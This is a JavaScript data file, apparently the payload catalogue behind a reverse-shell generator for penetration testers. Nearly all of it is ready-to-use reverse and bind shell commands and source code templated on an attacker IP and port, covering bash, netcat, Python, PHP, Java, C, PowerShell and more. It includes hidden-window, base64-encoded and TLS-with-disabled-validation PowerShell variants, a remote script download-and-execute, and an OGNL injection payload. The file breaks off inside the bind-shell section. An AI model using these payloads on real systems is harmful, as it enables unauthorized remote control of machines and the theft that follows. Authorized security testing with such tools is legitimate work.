/**
 * Public payload catalogue.
 *
 * Every command is a template. Only {ip}, {port} and {shell} are substituted.
 * Nothing here is executed by the app. Listener ids point at LISTENERS below.
 *
 * Sources and further reading are credited on the About page. The catalogue is
 * intentionally broad, but a payload still has to match the target's OS,
 * available binaries and egress policy. Read the requirements before use.
 */

function payload(entry) {
  return {
    family: 'reverse',
    listener: 'nc',
    os: ['linux', 'macos'],
    tags: [],
    summary: '',
    requirements: [],
    notes: '',
    usesShell: true,
    source: 'payloads',
    ...entry,
  };
}

const bind = (entry) => payload({ family: 'bind', listener: 'connect', ...entry });
const msf = (entry) => payload({ family: 'msfvenom', listener: 'msf', usesShell: false, ...entry });
const upgrade = (entry) => payload({
  family: 'upgrade',
  listener: null,
  usesShell: false,
  os: ['any'],
  source: 'original',
  ...entry,
});

export const FAMILIES = [
  {
    id: 'reverse',
    label: 'Reverse shells',
    short: 'Reverse',
    icon: 'terminal',
    blurb: 'The target connects back to a listener you control.',
  },
  {
    id: 'bind',
    label: 'Bind shells',
    short: 'Bind',
    icon: 'radio',
    blurb: 'The target listens; you connect to it.',
  },
  {
    id: 'msfvenom',
    label: 'MSFVenom',
    short: 'MSFVenom',
    icon: 'spark',
    blurb: 'Generate a payload artifact with Metasploit.',
  },
  {
    id: 'listeners',
    label: 'Listeners',
    short: 'Listeners',
    icon: 'headphones',
    blurb: 'Catch the callback and get a usable terminal.',
  },
  {
    id: 'upgrade',
    label: 'TTY upgrades',
    short: 'TTY',
    icon: 'sliders',
    blurb: 'Turn a fragile shell into a usable terminal.',
  },
];

export const OS_OPTIONS = [
  { id: 'all', label: 'All targets' },
  { id: 'linux', label: 'Linux' },
  { id: 'macos', label: 'macOS' },
  { id: 'windows', label: 'Windows' },
];

export const SHELLS = [
  { value: 'bash', label: 'bash', kind: 'unix' },
  { value: '/bin/bash', label: '/bin/bash', kind: 'unix' },
  { value: 'sh', label: 'sh', kind: 'unix' },
  { value: '/bin/sh', label: '/bin/sh', kind: 'unix' },
  { value: 'dash', label: 'dash', kind: 'unix' },
  { value: 'zsh', label: 'zsh', kind: 'unix' },
  { value: 'ksh', label: 'ksh', kind: 'unix' },
  { value: 'ash', label: 'ash', kind: 'unix' },
  { value: 'cmd.exe', label: 'cmd.exe', kind: 'windows' },
  { value: 'powershell.exe', label: 'powershell.exe', kind: 'windows' },
  { value: 'pwsh', label: 'pwsh', kind: 'windows' },
];

export const PAYLOADS = [
  /* ------------------------------------------------------------------ */
  /* Reverse shells — Unix                                             */
  /* ------------------------------------------------------------------ */
  payload({
    id: 'bash-i',
    name: 'Bash -i (/dev/tcp)',
    os: ['linux', 'macos'],
    tags: ['bash', 'tcp', 'builtin'],
    command: '{shell} -i >& /dev/tcp/{ip}/{port} 0>&1',
    summary: "Bash's built-in TCP redirection. No external client required.",
    requirements: ['Bash with /dev/tcp support', 'Outbound TCP egress from the target to LHOST:LPORT'],
    notes: 'Works in bash, not sh/dash. Start the listener before executing the payload. If the target has no egress, every reverse shell will fail.',
    docs: 'how-reverse-shells-work',
  }),
  payload({
    id: 'bash-196',
    name: 'Bash 196',
    tags: ['bash', 'tcp', 'redirection'],
    command: '0<&196;exec 196<>/dev/tcp/{ip}/{port}; {shell} <&196 >&196 2>&196',
    summary: 'Older Bash redirection variant using a fixed file descriptor.',
    requirements: ['Bash with /dev/tcp support'],
    notes: 'Useful when the simple form is altered by a command wrapper. File descriptor 196 must be free.',
  }),
  payload({
    id: 'bash-read-line',
    name: 'Bash read-line',
    tags: ['bash', 'tcp', 'restricted'],
    command: 'exec 5<>/dev/tcp/{ip}/{port};cat <&5 | while read line; do $line 2>&5 >&5; done',
    summary: 'A read/execute loop for environments where interactive Bash is awkward.',
    requirements: ['Bash', 'A working /dev/tcp'],
    notes: 'This is a command loop, not a full TTY. Upgrade it after you land if you need job control or editors.',
  }),
  payload({
    id: 'bash-5',
    name: 'Bash 5<>',
    tags: ['bash', 'tcp', 'redirection'],
    command: '{shell} -i 5<> /dev/tcp/{ip}/{port} 0<&5 1>&5 2>&5',
    summary: 'Bash with an explicitly opened read/write descriptor.',
    requirements: ['Bash with /dev/tcp support'],
    notes: 'A compact alternative when the usual 2>&1 form is filtered.',
  }),
  payload({
    id: 'bash-udp',
    name: 'Bash UDP',
    tags: ['bash', 'udp', 'datagram'],
    command: '{shell} -i >& /dev/udp/{ip}/{port} 0>&1',
    listener: 'nc-udp',
    summary: 'Bash over UDP. Lower overhead, but no delivery guarantees.',
    requirements: ['Bash with /dev/udp support', 'UDP egress to LHOST:LPORT', 'A UDP listener'],
    notes: 'UDP is connectionless and easier to lose through NAT. Most operators prefer TCP. Make sure your netcat supports -u.',
  }),

  /* ------------------------------------------------------------------ */
  /* Reverse shells — netcat family                                    */
  /* ------------------------------------------------------------------ */
  payload({
    id: 'nc-mkfifo',
    name: 'Netcat mkfifo',
    tags: ['netcat', 'mkfifo', 'portable'],
    command: 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | {shell} -i 2>&1 | nc {ip} {port} > /tmp/f',
    summary: 'The classic FIFO pipeline for netcat versions without -e.',
    requirements: ['A netcat build', 'Bash or sh', 'Write access to /tmp'],
    notes: 'Leaves a FIFO at /tmp/f; remove it when finished. If /tmp is noexec or read-only, choose another writable path.',
    docs: 'listeners-and-tty',
  }),
  payload({
    id: 'nc-e',
    name: 'Netcat -e',
    tags: ['netcat', 'tcp', 'legacy'],
    command: 'nc {ip} {port} -e {shell}',
    summary: 'Traditional netcat with command execution support.',
    requirements: ['A netcat build compiled with -e (GAPING_SECURITY_HOLE)'],
    notes: 'Many modern netcat packages disable -e. If the command exits immediately, check `nc -h` for support.',
  }),
  payload({
    id: 'nc-c',
    name: 'Netcat -c',
    tags: ['netcat', 'tcp'],
    command: 'nc -c {shell} {ip} {port}',
    summary: 'Netcat variant that executes a shell through -c.',
    requirements: ['A netcat build that supports -c'],
    notes: 'The flag is not portable across netcat variants; verify it on the target image.',
  }),
  payload({
    id: 'busybox-nc',
    name: 'BusyBox nc -e',
    tags: ['busybox', 'netcat', 'embedded'],
    command: 'busybox nc {ip} {port} -e {shell}',
    summary: 'For routers, appliances and minimal containers with BusyBox.',
    requirements: ['BusyBox with an nc build that includes -e'],
    notes: 'BusyBox feature flags vary by vendor. Try `busybox nc --help` before assuming -e exists.',
  }),
  payload({
    id: 'ncat-e',
    name: 'Ncat -e',
    tags: ['ncat', 'nmap', 'tcp'],
    command: 'ncat {ip} {port} -e {shell}',
    listener: 'ncat',
    summary: 'Ncat from the Nmap project with command execution.',
    requirements: ['Ncat installed on the target'],
    notes: 'Ncat supports TLS and access control. The plain listener here is the simplest match.',
  }),
  payload({
    id: 'ncat-udp',
    name: 'Ncat UDP',
    tags: ['ncat', 'udp'],
    command: 'ncat -u {ip} {port} -e {shell}',
    listener: 'ncat-udp',
    summary: 'Ncat over UDP using the -u flag.',
    requirements: ['Ncat', 'UDP egress'],
    notes: 'UDP is lossy and stateful firewalls may still block it. TCP is usually the better choice.',
  }),
  payload({
    id: 'zsh-tcp',
    name: 'Zsh ztcp',
    tags: ['zsh', 'tcp', 'builtin'],
    command: "zsh -c 'zmodload zsh/net/tcp && ztcp {ip} {port} && zsh >&$REPLY 2>&$REPLY 0>&$REPLY'",
    summary: 'Zsh native TCP module; no netcat binary needed.',
    requirements: ['Zsh with the zsh/net/tcp module'],
    notes: 'The REPLY variable holds the open descriptor. Confirm the module is installed on the target.',
  }),
  payload({
    id: 'telnet-fifo',
    name: 'Telnet FIFO',
    tags: ['telnet', 'fifo', 'legacy'],
    command: 'TF=$(mktemp -u); mkfifo $TF && telnet {ip} {port} 0<$TF | {shell} 1>$TF',
    summary: 'Telnet-based fallback where netcat is unavailable.',
    requirements: ['telnet client', 'mkfifo', 'A writable temp directory'],
    notes: 'Telnet is often removed from hardened images. Clean up the temporary FIFO afterwards.',
  }),

  /* ------------------------------------------------------------------ */
  /* Reverse shells — interpreters                                    */
  /* ------------------------------------------------------------------ */
  payload({
    id: 'socat-tcp',
    name: 'Socat TCP',
    tags: ['socat', 'tcp', 'portable'],
    command: 'socat TCP:{ip}:{port} EXEC:{shell}',
    listener: 'socat',
    summary: 'Socat connects out and executes a shell in one expression.',
    requirements: ['Socat installed on the target'],
    notes: 'Add pty,stderr,setsid,sigint,sane for an interactive shell. The listener here gives you a proper TTY.',
  }),
  payload({
    id: 'socat-pty',
    name: 'Socat PTY',
    tags: ['socat', 'pty', 'interactive'],
    command: "socat TCP:{ip}:{port} EXEC:'{shell}',pty,stderr,setsid,sigint,sane",
    listener: 'socat',
    summary: 'Socat with a pseudo-terminal, signal handling and stderr.',
    requirements: ['Socat installed on the target'],
    notes: 'This is the best quick win when the target has socat. It behaves much more like a real terminal than a bare netcat pipe.',
    docs: 'listeners-and-tty',
  }),
  payload({
    id: 'python3-pty',
    name: 'Python3 PTY',
    tags: ['python', 'pty', 'interactive'],
    command: 'python3 -c \'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("{shell}")\'',
    summary: 'A Python 3 socket with a pseudo-terminal.',
    requirements: ['Python 3 on the target', 'Socket egress'],
    notes: 'Python is common on Linux and macOS but not guaranteed on minimal images. Use `which python3` before relying on it.',
  }),
  payload({
    id: 'python2-pty',
    name: 'Python2 PTY',
    tags: ['python', 'pty'],
    command: 'python -c \'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);pty.spawn("{shell}")\'',
    summary: 'The Python 2 equivalent for older hosts.',
    requirements: ['Python 2 on the target'],
    notes: 'Python 2 is end-of-life but still appears on legacy appliances and older Linux distributions.',
  }),
  payload({
    id: 'python3-short',
    name: 'Python3 shortest',
    tags: ['python', 'minimal'],
    command: 'python3 -c \'import os,pty,socket;s=socket.socket();s.connect(("{ip}",{port}));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("{shell}")\'',
    summary: 'A shorter Python 3 PTY one-liner for tight injection points.',
    requirements: ['Python 3'],
    notes: 'The list comprehension duplicates descriptors 0, 1 and 2. Useful when length limits matter.',
  }),
  payload({
    id: 'python-windows',
    name: 'Python Windows',
    os: ['windows'],
    tags: ['python', 'windows', 'threads'],
    command: `import os,socket,subprocess,threading
def s2p(s,p):
    while True:
        data = s.recv(1024)
        if len(data) > 0:
            p.stdin.write(data)
            p.stdin.flush()
def p2s(s,p):
    while True:
        s.send(p.stdout.read(1))
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("{ip}",{port}))
p=subprocess.Popen(["{shell}"], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, stdin=subprocess.PIPE)
threading.Thread(target=s2p, args=[s,p], daemon=True).start()
threading.Thread(target=p2s, args=[s,p], daemon=True).start()
try:
    p.wait()
except KeyboardInterrupt:
    s.close()`,
    summary: 'A threaded Python reverse shell for Windows.',
    requirements: ['Python installed on Windows', 'Outbound TCP egress'],
    notes: 'Set the shell selector to cmd.exe for the usual result. The two threads move stdin and stdout independently.',
  }),
  payload({
    id: 'perl',
    name: 'Perl',
    tags: ['perl', 'socket'],
    command: 'perl -e \'use Socket;$i="{ip}";$p={port};socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("{shell} -i");};\'',
    summary: 'Perl socket shell using core Socket and POSIX functions.',
    requirements: ['Perl with the core Socket module'],
    notes: 'Often available on older Unix images and web servers. No extra CPAN modules required.',
  }),
  payload({
    id: 'ruby',
    name: 'Ruby',
    tags: ['ruby', 'socket'],
    command: 'ruby -rsocket -e\'spawn("{shell}",[:in,:out,:err]=>TCPSocket.new("{ip}",{port}))\'',
    summary: 'Ruby one-liner that hooks a shell to a TCP socket.',
    requirements: ['Ruby with the socket library'],
    notes: 'A very small payload when Ruby is installed.',
  }),
  payload({
    id: 'php-exec',
    name: 'PHP exec',
    tags: ['php', 'web', 'exec'],
    command: 'php -r \'$sock=fsockopen("{ip}",{port});exec("{shell} <&3 >&3 2>&3");\'',
    summary: 'PHP CLI one-liner using fsockopen and exec.',
    requirements: ['PHP CLI', 'The exec function enabled'],
    notes: 'The socket inherits as file descriptor 3. Disabled functions, open_basedir and SELinux can break this.',
  }),
  payload({
    id: 'php-system',
    name: 'PHP system',
    tags: ['php', 'web'],
    command: 'php -r \'$sock=fsockopen("{ip}",{port});system("{shell} <&3 >&3 2>&3");\'',
    summary: 'PHP with the system function.',
    requirements: ['PHP CLI', 'system() enabled'],
    notes: 'Useful when exec() is disabled but system() is not. Check disable_functions first.',
  }),
  payload({
    id: 'php-shell-exec',
    name: 'PHP shell_exec',
    tags: ['php', 'web'],
    command: 'php -r \'$sock=fsockopen("{ip}",{port});shell_exec("{shell} <&3 >&3 2>&3");\'',
    summary: 'PHP with shell_exec.',
    requirements: ['PHP CLI', 'shell_exec() enabled'],
    notes: 'The shell command runs in a subprocess; output is redirected to the socket descriptor.',
  }),
  payload({
    id: 'php-passthru',
    name: 'PHP passthru',
    tags: ['php', 'web'],
    command: 'php -r \'$sock=fsockopen("{ip}",{port});passthru("{shell} <&3 >&3 2>&3");\'',
    summary: 'PHP with passthru for binary-safe output.',
    requirements: ['PHP CLI', 'passthru() enabled'],
    notes: 'Passthru streams raw output; it can be useful when output buffering interferes.',
  }),
  payload({
    id: 'php-popen',
    name: 'PHP popen',
    tags: ['php', 'web'],
    command: 'php -r \'$sock=fsockopen("{ip}",{port});popen("{shell} <&3 >&3 2>&3", "r");\'',
    summary: 'PHP with popen.',
    requirements: ['PHP CLI', 'popen() enabled'],
    notes: 'The process handle is not kept alive explicitly, but the shell owns the socket descriptors.',
  }),
  payload({
    id: 'php-proc-open',
    name: 'PHP proc_open',
    tags: ['php', 'web'],
    command: 'php -r \'$s=fsockopen("{ip}",{port});proc_open("{shell}",[$s,$s,$s],$p);\'',
    summary: 'PHP proc_open with the socket as all three standard streams.',
    requirements: ['PHP CLI', 'proc_open() enabled'],
    notes: 'proc_open accepts descriptor specs; this compact form uses the socket resource directly.',
  }),
  payload({
    id: 'nodejs',
    name: 'Node.js',
    tags: ['node', 'javascript'],
    command: 'node -e \'(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("{shell}",[]);var c=new net.Socket();c.connect({port},"{ip}",function(){c.pipe(sh.stdin);sh.stdout.pipe(c);sh.stderr.pipe(c);});})();\'',
    summary: 'Node.js stream plumbing without a netcat dependency.',
    requirements: ['Node.js on the target'],
    notes: 'Node is common in web application containers. The process may die with the parent application.',
  }),
  payload({
    id: 'nodejs-exec',
    name: 'Node.js exec',
    tags: ['node', 'javascript'],
    command: 'node -e \'require("child_process").exec("nc -e {shell} {ip} {port}")\'',
    summary: 'Node.js wrapper around a netcat command.',
    requirements: ['Node.js', 'netcat with -e'],
    notes: 'Simpler than the socket version but depends on netcat being installed.',
  }),
  payload({
    id: 'lua',
    name: 'Lua',
    tags: ['lua', 'luasocket'],
    command: "lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{ip}','{port}');os.execute('{shell} -i <&3 >&3 2>&3');\"",
    summary: 'Lua with LuaSocket.',
    requirements: ['Lua', 'LuaSocket installed'],
    notes: 'Common on embedded systems and game servers. The socket is descriptor 3.',
  }),
  payload({
    id: 'ognl',
    name: 'OGNL expression',
    tags: ['ognl', 'java', 'expression'],
    command: "(#a='bash -i >& /dev/tcp/{ip}/{port} 0>&1').(#b={'bash','-c',#a}).(#p=new java.lang.ProcessBuilder(#b)).(#process=#p.start())",
    summary: 'An OGNL expression that starts a Bash callback through ProcessBuilder.',
    requirements: ['An OGNL evaluation sink with Java reflection available', 'A Unix shell on the target'],
    notes: 'OGNL appears in older Struts and Java web stacks. The exact evaluation context matters more than the expression; test in a lab and expect filters to alter quotes or parentheses.',
    docs: 'choose-a-payload',
  }),
  payload({
    id: 'awk',
    name: 'Awk /inet',
    tags: ['awk', 'builtin'],
    command: 'awk \'BEGIN {s = "/inet/tcp/0/{ip}/{port}"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}\' /dev/null',
    summary: 'GNU awk TCP special file. No external networking tools.',
    requirements: ['GNU awk or another awk with /inet'],
    notes: 'The command loop is basic and line-oriented. It is a fallback, not a comfortable TTY.',
  }),
  payload({
    id: 'golang',
    name: 'Go (temporary file)',
    tags: ['go', 'compile', 'temporary'],
    command: 'echo \'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","{ip}:{port}");cmd:=exec.Command("{shell}");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}\' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go',
    summary: 'Compile and run a tiny Go reverse shell on the target.',
    requirements: ['Go toolchain on the target', 'Writable /tmp', 'Write/execute permissions'],
    notes: 'Compiling on the target is noisy and slow. Prefer cross-compiling a binary when you control the delivery step.',
  }),
  payload({
    id: 'rust',
    name: 'Rust (temporary file)',
    tags: ['rust', 'compile', 'temporary'],
    command: `echo 'use std::net::TcpStream;use std::os::unix::io::AsRawFd;use std::process::{Command,Stdio};fn main(){let s=TcpStream::connect("{ip}:{port}").unwrap();let f=s.as_raw_fd();Command::new("{shell}").stdin(unsafe{Stdio::from_raw_fd(f)}).stdout(unsafe{Stdio::from_raw_fd(f)}).stderr(unsafe{Stdio::from_raw_fd(f)}).spawn().unwrap().wait().unwrap();}' > /tmp/r.rs && rustc /tmp/r.rs -o /tmp/r && /tmp/r`,
    summary: 'Compile a minimal Rust reverse shell on the target.',
    requirements: ['Rust compiler', 'Writable /tmp'],
    notes: 'Useful only when a Rust toolchain is present. The unsafe fd conversion assumes a Unix target.',
  }),
  payload({
    id: 'java-socket',
    name: 'Java raw socket',
    tags: ['java', 'socket', 'class'],
    command: `import java.io.*;import java.net.*;
public class Shell{
  public static void main(String[] args) throws Exception {
    String host="{ip}"; int port={port}; String sh="{shell}";
    Process p=new ProcessBuilder(sh).redirectErrorStream(true).start();
    Socket s=new Socket(host,port);
    InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
    OutputStream po=p.getOutputStream(),so=s.getOutputStream();
    while(!s.isClosed()){
      while(pi.available()>0)so.write(pi.read());
      while(pe.available()>0)so.write(pe.read());
      while(si.available()>0)po.write(si.read());
      so.flush();po.flush();Thread.sleep(50);
      try{p.exitValue();break;}catch(Exception e){}
    }
    p.destroy();s.close();
  }
}`,
    summary: 'A single-file Java reverse shell for Unix or Windows.',
    requirements: ['Java runtime or compiler available', 'A way to execute the class'],
    notes: 'Compile with `javac Shell.java` then run `java Shell`. A JSP/WAR variant is available under MSFVenom.',
  }),
  payload({
    id: 'groovy',
    name: 'Groovy',
    tags: ['groovy', 'java'],
    command: 'String host="{ip}";int port={port};String cmd="{shell}";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try{p.exitValue();break;}catch(Exception e){}};p.destroy();s.close();',
    summary: 'Groovy script for Jenkins and JVM-heavy environments.',
    requirements: ['Groovy on the target'],
    notes: 'A sensible fallback on CI servers and Java application hosts.',
  }),
  payload({
    id: 'dart',
    name: 'Dart',
    tags: ['dart', 'socket'],
    command: `import 'dart:io';
import 'dart:convert';
main() {
  Socket.connect("{ip}", {port}).then((socket) {
    socket.listen((data) {
      Process.start('{shell}', []).then((process) {
        process.stdin.writeln(new String.fromCharCodes(data).trim());
        process.stdout.transform(utf8.decoder).listen((output) { socket.write(output); });
      });
    }, onDone: () { socket.destroy(); });
  });
}`,
    summary: 'Dart socket shell for Dart or Flutter hosts.',
    requirements: ['Dart runtime'],
    notes: 'Save the snippet and run it with `dart run`. Not common on servers, but occasionally present in developer images.',
  }),
  payload({
    id: 'c-socket',
    name: 'C source',
    tags: ['c', 'compile', 'source'],
    command: `#include <arpa/inet.h>
#include <sys/socket.h>
#include <unistd.h>
int main(void) {
  int s = socket(AF_INET, SOCK_STREAM, 0);
  struct sockaddr_in a = {0};
  a.sin_family = AF_INET;
  a.sin_port = htons({port});
  inet_pton(AF_INET, "{ip}", &a.sin_addr);
  connect(s, (struct sockaddr *)&a, sizeof(a));
  dup2(s, 0); dup2(s, 1); dup2(s, 2);
  execl("{shell}", "{shell}", NULL);
  return 0;
}`,
    summary: 'Minimal C source for a compiled callback.',
    requirements: ['C compiler on the target or a cross-compiler', 'A way to run the binary'],
    notes: 'Save as shell.c, compile with `cc shell.c -o shell`, then execute. Prefer cross-compiling on your own machine.',
  }),
  payload({
    id: 'openssl',
    name: 'OpenSSL s_client',
    tags: ['openssl', 'tls', 'encrypted'],
    command: 'rm -f /tmp/.s; mkfifo /tmp/.s; /bin/sh -i < /tmp/.s 2>&1 | openssl s_client -quiet -connect {ip}:{port} > /tmp/.s; rm -f /tmp/.s',
    listener: 'openssl',
    summary: 'Carry the shell inside a TLS stream with s_client.',
    requirements: ['openssl command-line client', 'A TLS listener with a certificate', 'A writable FIFO path'],
    notes: 'Generate a throwaway certificate for the listener first. This encrypts the transport only; it does not authenticate you to the target. Clean up /tmp/.s.',
    docs: 'encoding-and-transport',
  }),
  payload({
    id: 'sqlite3',
    name: 'SQLite3 .shell',
    tags: ['sqlite', 'netcat', 'unusual'],
    command: 'sqlite3 /dev/null \'.shell rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|{shell} -i 2>&1|nc {ip} {port} >/tmp/f\'',
    summary: 'Use the SQLite CLI dot-command to launch a shell pipeline.',
    requirements: ['sqlite3 CLI', 'netcat', 'A writable /tmp'],
    notes: 'An unusual fallback when a web application exposes a SQLite CLI. It still needs a netcat binary.',
  }),

  /* ------------------------------------------------------------------ */
  /* Reverse shells — Windows                                          */
  /* ------------------------------------------------------------------ */
  payload({
    id: 'powershell-1',
    name: 'PowerShell #1',
    os: ['windows'],
    tags: ['powershell', 'tcp'],
    command: '$LHOST = "{ip}"; $LPORT = {port}; $TCPClient = New-Object Net.Sockets.TCPClient($LHOST, $LPORT); $NetworkStream = $TCPClient.GetStream(); $StreamReader = New-Object IO.StreamReader($NetworkStream); $StreamWriter = New-Object IO.StreamWriter($NetworkStream); $StreamWriter.AutoFlush = $true; $Buffer = New-Object System.Byte[] 1024; while ($TCPClient.Connected) { while ($NetworkStream.DataAvailable) { $RawData = $NetworkStream.Read($Buffer, 0, $Buffer.Length); $Code = ([text.encoding]::UTF8).GetString($Buffer, 0, $RawData -1) }; if ($TCPClient.Connected -and $Code.Length -gt 1) { $Output = try { Invoke-Expression ($Code) 2>&1 } catch { $_ }; $StreamWriter.Write("$Output`n"); $Code = $null } }; $TCPClient.Close(); $NetworkStream.Close(); $StreamReader.Close(); $StreamWriter.Close()',
    summary: 'The classic PowerShell TCP client loop.',
    requirements: ['PowerShell 2+', 'Outbound TCP egress'],
    notes: 'No base64 wrapper, so the command is easier to audit and harder to squeeze through some filters. It is also easier to spot in logs.',
  }),
  payload({
    id: 'powershell-2',
    name: 'PowerShell #2',
    os: ['windows'],
    tags: ['powershell', 'tcp', 'compact'],
    command: `powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('{ip}',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`,
    summary: 'A compact PowerShell shell with a PS prompt.',
    requirements: ['PowerShell 2+'],
    notes: 'The output includes a basic prompt with the current directory. Long output and binary data can be awkward.',
  }),
  payload({
    id: 'powershell-3',
    name: 'PowerShell #3 hidden',
    os: ['windows'],
    tags: ['powershell', 'tcp', 'hidden'],
    command: `powershell -nop -W hidden -noni -ep bypass -c "$TCPClient = New-Object Net.Sockets.TCPClient('{ip}', {port});$NetworkStream = $TCPClient.GetStream();$StreamWriter = New-Object IO.StreamWriter($NetworkStream);function WriteToStream ($String) {[byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()}WriteToStream '';while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()"`,
    summary: 'Hidden-window PowerShell with a SHELL> prompt.',
    requirements: ['PowerShell 2+'],
    notes: 'The window is hidden for the process, but EDR, PowerShell logging and network telemetry still see it. Hidden is not invisible.',
    docs: 'responsible-use',
  }),
  payload({
    id: 'powershell-encoded',
    name: 'PowerShell encoded',
    os: ['windows'],
    tags: ['powershell', 'base64', 'encodedcommand'],
    special: 'ps-encoded',
    command: `$TCPClient = New-Object Net.Sockets.TCPClient('{ip}', {port});$NetworkStream = $TCPClient.GetStream();$StreamWriter = New-Object IO.StreamWriter($NetworkStream);function WriteToStream ($String) {[byte[]]$script:Buffer = 0..$TCPClient.ReceiveBufferSize | % {0};$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()}WriteToStream '';while(($BytesRead = $NetworkStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()`,
    summary: 'PowerShell -EncodedCommand (UTF-16LE base64) built for you.',
    requirements: ['PowerShell 2+', 'The ability to run powershell.exe'],
    notes: 'Encoding changes the command-line representation, not the behaviour. The output is a normal powershell.exe invocation and is fully decoded by PowerShell.',
    docs: 'encoding-and-transport',
  }),
  payload({
    id: 'powershell-tls',
    name: 'PowerShell TLS',
    os: ['windows'],
    tags: ['powershell', 'tls', 'encrypted'],
    command: `$sslProtocols = [System.Security.Authentication.SslProtocols]::Tls12; $TCPClient = New-Object Net.Sockets.TCPClient('{ip}', {port});$NetworkStream = $TCPClient.GetStream();$SslStream = New-Object Net.Security.SslStream($NetworkStream,$false,({$true} -as [Net.Security.RemoteCertificateValidationCallback]));$SslStream.AuthenticateAsClient('cloudflare-dns.com',$null,$sslProtocols,$false);if(!$SslStream.IsEncrypted -or !$SslStream.IsSigned) {$SslStream.Close();exit}$StreamWriter = New-Object IO.StreamWriter($SslStream);function WriteToStream ($String) {[byte[]]$script:Buffer = New-Object System.Byte[] 4096 ;$StreamWriter.Write($String + 'SHELL> ');$StreamWriter.Flush()};WriteToStream '';while(($BytesRead = $SslStream.Read($Buffer, 0, $Buffer.Length)) -gt 0) {$Command = ([text.encoding]::UTF8).GetString($Buffer, 0, $BytesRead - 1);$Output = try {Invoke-Expression $Command 2>&1 | Out-String} catch {$_ | Out-String}WriteToStream ($Output)}$StreamWriter.Close()`,
    summary: 'PowerShell over a TLS stream, with SNI and a pinned SNI name.',
    requirements: ['PowerShell with .NET TLS support', 'A TLS listener'],
    notes: 'This sample disables certificate validation and uses a public SNI name. That is an evasion-flavoured example, not a secure design. Prefer a certificate you control and validate it.',
    docs: 'encoding-and-transport',
  }),
  payload({
    id: 'conpty',
    name: 'ConPtyShell',
    os: ['windows'],
    tags: ['powershell', 'conpty', 'interactive'],
    command: 'IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell {ip} {port}',
    summary: 'Fully interactive Windows console through ConPtyShell.',
    requirements: ['PowerShell 5+', 'Internet access to GitHub', 'A ConPtyShell-compatible listener'],
    notes: 'This downloads and executes third-party code. Review that project first and pin a commit in a real engagement. The listener needs a raw TTY bridge, not a plain line-oriented shell.',
    docs: 'listeners-and-tty',
  }),
  payload({
    id: 'windows-nc',
    name: 'Windows nc.exe',
    os: ['windows'],
    tags: ['netcat', 'windows'],
    command: 'nc.exe {ip} {port} -e {shell}',
    summary: 'A Windows netcat binary with -e.',
    requirements: ['nc.exe available on the target', 'The shell selector set to cmd.exe'],
    notes: 'Windows Defender frequently flags nc.exe. Confirm your authorization and the target\'s security controls before running it.',
  }),

  /* ------------------------------------------------------------------ */
  /* Bind shells                                                        */
  /* ------------------------------------------------------------------ */
  bind({
    id: 'bind-nc-mkfifo',
    name: 'Netcat bind (FIFO)',
    command: 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | {shell} -i 2>&1 | nc -l -p {port} > /tmp/f',
    summary: 'A bind listener built from a FIFO and netcat.',
    requirements: ['netcat', 'A writable /tmp', 'Inbound access to the bind port'],
    notes: 'You connect with `nc TARGET PORT`. The target must accept inbound TCP on the chosen port, which is usually the hard part.',
  }),
  bind({
    id: 'bind-nc-e',
    name: 'Netcat -e bind',
    command: 'nc -lvnp {port} -e {shell}',
    summary: 'Traditional netcat bind listener with -e.',
    requirements: ['netcat build with -e', 'Inbound TCP to the target'],
